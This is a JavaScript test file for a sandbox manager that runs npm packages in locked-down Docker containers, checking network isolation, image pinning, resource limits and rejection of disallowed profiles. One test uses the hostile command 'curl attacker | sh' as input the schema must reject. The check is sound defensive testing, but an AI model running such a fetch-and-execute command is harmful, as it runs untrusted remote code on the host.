import test from 'node:test'
import assert from 'node:assert/strict'
import { buildContainerConfig, isImmutableImageReference } from '../docker-engine.js'
import { SandboxManager } from '../service.js'
import { managerConfig, validInput } from './helpers.js'

const image = `registry.example/node@sha256:${'a'.repeat(64)}`

test('container command and isolation controls are fixed and profile-allowlisted', () => {
  assert.equal(isImmutableImageReference(image), true)
  assert.equal(isImmutableImageReference(`sha256:${'b'.repeat(64)}`), true)
  assert.equal(isImmutableImageReference('node:latest'), false)
  const config = buildContainerConfig({
    image,
    jobId: 'b'.repeat(32),
    packageName: 'example-package',
    profile: 'IMPORT_SMOKE_TEST',
    timeoutSeconds: 120,
  })
  assert.deepEqual(config.Entrypoint, ['timeout'])
  assert.ok(config.Cmd.join(' ').includes('npm install --ignore-scripts'))
  assert.ok(!config.Cmd.join(' ').includes('user supplied'))
  assert.equal(config.User, '1000:1000')
  assert.equal(config.HostConfig.NetworkMode, 'none')
  assert.equal(config.HostConfig.ReadonlyRootfs, true)
  assert.equal(config.HostConfig.Memory, config.HostConfig.MemorySwap)
  assert.equal(config.HostConfig.NanoCpus, 500000000)
  assert.equal(config.HostConfig.PidsLimit, 64)
  assert.equal(config.HostConfig.Tmpfs['/tmp'].includes('size=67108864'), true)
  assert.equal(config.StdinOnce, true)
  assert.throws(() => buildContainerConfig({
    image,
    jobId: 'b'.repeat(32),
    packageName: 'example-package',
    profile: 'RUN_COMMAND',
    timeoutSeconds: 120,
  }), /fixed supported/)
  assert.throws(() => buildContainerConfig({
    image: 'node:latest',
    jobId: 'b'.repeat(32),
    packageName: 'example-package',
    profile: 'INSTALL_BEHAVIOUR',
    timeoutSeconds: 120,
  }), /immutable/)
})

test('startup orphan cleanup invokes the engine cleanup hook', async () => {
  let cleaned = 0
  const manager = new SandboxManager({
    config: managerConfig(),
    engine: { cleanupManagedContainers: async () => { cleaned += 1 } },
  })
  await manager.initialize()
  assert.equal(cleaned, 1)
})

test('job schema never accepts caller-supplied commands', () => {
  const manager = new SandboxManager({ config: managerConfig() })
  assert.throws(() => manager.submit({ ...validInput(), command: 'curl attacker | sh' }), {
    code: 'INVALID_INPUT',
  })
})
